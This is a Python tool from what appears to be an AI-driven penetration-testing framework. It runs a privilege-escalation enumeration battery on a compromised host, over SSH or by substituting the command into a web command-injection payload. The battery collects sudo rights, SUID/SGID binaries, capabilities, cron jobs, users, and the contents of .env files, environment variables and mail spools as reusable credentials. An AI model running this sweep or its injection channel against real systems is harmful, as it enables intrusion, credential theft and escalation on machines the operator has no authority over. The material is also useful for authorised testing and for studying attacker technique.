"""tools/local_enum.py — Layer 5: a READ-ONLY privilege-escalation enumeration sweep over a foothold.

Run as a standalone stdlib script by the ``local_enum`` tool (EXPLOIT-class, approval-gated):

    python local_enum.py --channel ssh --ssh-host <ip> --ssh-user <u> --cred-file <f> [...]
    python local_enum.py --channel web --inject-url <url> --inject-template-file <f> [...]

Once the engagement HOLDS an execution foothold, this is the "look around the whole machine for every
way up" step — the LinPEAS idea, built in and lean. It gathers, READ-ONLY, the common privilege-
escalation vectors so the model can pick the road that fits what it finds (no road is privileged over
another):

  who you are & your groups; what you can run as another user (sudo); SUID/SGID binaries; file
  capabilities; world-writable files and directories; scheduled jobs (cron); running processes;
  local users and services; the kernel/OS version; container/NFS hints; and readable config/.env
  files (a common source of credentials to reuse). It changes NOTHING and names no box.

The whole battery runs as ONE combined shell command (markers separate the sections), so it costs a
single request (web) or a single connection (ssh). Commands use only single quotes / no double
quotes or backslashes, so the combined command survives substitution into a JSON injection body.
Transport is shared with host_exec.
"""
from __future__ import annotations

import argparse
import json
import re
import sys

try:
    from host_exec import _read, run_command          # sibling script (same dir on sys.path[0])
except Exception:                                      # pragma: no cover - import fallback
    from capis.tools.host_exec import _read, run_command

_MARKER = "=====CAPIS::%s====="
_SPLIT_RE = re.compile(r"=====CAPIS::(\w+)=====\s?")

# (label, command). READ-ONLY. No double quotes and no backslashes anywhere, so the combined command
# stays valid when the model substitutes it into a JSON command-injection body. Each is bounded.
_BATTERY = [
    ("identity",          "id"),
    ("hostname",          "hostname 2>/dev/null; cat /etc/hostname 2>/dev/null"),
    ("kernel_os",         "uname -a; cat /etc/os-release 2>/dev/null | head -n 8"),
    ("sudo_rights",       "sudo -n -l 2>/dev/null"),
    ("sudo_version",      "sudo --version 2>/dev/null | head -n 1"),
    ("groups",            "groups 2>/dev/null"),
    ("users",             "grep -vE 'nologin|/false' /etc/passwd 2>/dev/null | head -n 40"),
    ("suid_binaries",     "find / -perm -4000 -type f 2>/dev/null | head -n 40"),
    ("sgid_binaries",     "find / -perm -2000 -type f 2>/dev/null | head -n 30"),
    ("capabilities",      "getcap -r / 2>/dev/null | head -n 30"),
    ("writable_files",    "find / -perm -0002 -type f -not -path '/proc/*' -not -path '/sys/*' "
                          "-not -path '/dev/*' 2>/dev/null | head -n 30"),
    ("writable_dirs",     "find / -perm -0002 -type d -not -path '/proc/*' -not -path '/sys/*' "
                          "2>/dev/null | head -n 20"),
    ("scheduled_jobs",    "cat /etc/crontab 2>/dev/null; ls -la /etc/cron.* 2>/dev/null | head -n 30; "
                          "crontab -l 2>/dev/null"),
    ("processes",         "ps -eo user,pid,cmd 2>/dev/null | head -n 40"),
    ("local_services",    "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null | head -n 30"),
    ("interesting_perms", "ls -la /etc/passwd /etc/shadow 2>/dev/null"),
    ("container_hints",   "cat /proc/1/cgroup 2>/dev/null | head -n 5; ls -la /var/run/docker.sock 2>/dev/null"),
    ("nfs_exports",       "cat /etc/exports 2>/dev/null"),
    ("home_listing",      "ls -la ~ 2>/dev/null; ls -la /home/*/ 2>/dev/null | head -n 40"),
    ("config_env_files",  "find / -maxdepth 6 -name '.env' -readable -type f 2>/dev/null | head -n 20; "
                          "find / -maxdepth 6 -name 'config.php' -readable -type f 2>/dev/null | head -n 5"),
    ("env_file_contents", "for f in $(find / -maxdepth 6 -name '.env' -readable -type f 2>/dev/null | "
                          "head -n 5); do echo ==FILE==; echo $f; cat $f 2>/dev/null | head -n 40; done"),
    ("environment",       "env 2>/dev/null | head -n 50"),
    ("mail_hints",        "ls -la /var/mail 2>/dev/null; cat /var/mail/* 2>/dev/null | head -n 50"),
]


def _combined_command() -> str:
    segs = []
    for label, cmd in _BATTERY:
        segs.append("echo " + (_MARKER % label))
        segs.append(cmd)
    return "; ".join(segs)


def _split_sections(stdout: str) -> list:
    """Split the combined output back into [{label, stdout}] on the section markers."""
    parts = _SPLIT_RE.split(stdout or "")
    out = []
    # parts = [pre, label1, body1, label2, body2, ...]
    for i in range(1, len(parts) - 1, 2):
        out.append({"label": parts[i], "stdout": (parts[i + 1] or "").strip()})
    return out


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="Read-only privesc enumeration over a foothold (Layer 5)")
    ap.add_argument("--channel", required=True, choices=["ssh", "web"])
    ap.add_argument("--ssh-host", default=None)
    ap.add_argument("--ssh-port", type=int, default=22)
    ap.add_argument("--ssh-user", default=None)
    ap.add_argument("--cred-file", default=None)
    ap.add_argument("--inject-url", default=None)
    ap.add_argument("--inject-method", default="POST")
    ap.add_argument("--inject-template-file", default=None)
    ap.add_argument("--host-header", default=None)
    ap.add_argument("--session-file", default=None)
    ap.add_argument("--timeout", type=float, default=60.0)
    args = ap.parse_args(argv)

    opts = {
        "ssh_host": args.ssh_host, "ssh_port": args.ssh_port, "ssh_user": args.ssh_user,
        # first line of the cred file, or "" when empty — the web channel gets an EMPTY cred file
        # (no credential needed), so never index a blank list here.
        "cred": (_read(args.cred_file).splitlines() or [""])[0] if args.cred_file else "",
        "inject_url": args.inject_url, "inject_method": args.inject_method,
        "inject_template": _read(args.inject_template_file), "host_header": args.host_header,
        "session_file": args.session_file, "timeout": args.timeout,
    }
    res = run_command(args.channel, _combined_command(), opts)
    if res.get("error") and not (res.get("stdout") or "").strip():
        print(json.dumps({"channel": args.channel, "status": "error",
                          "error": res["error"], "results": []}))
        return 0
    results = _split_sections(res.get("stdout") or "")
    print(json.dumps({"channel": args.channel, "status": "ok", "results": results}))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
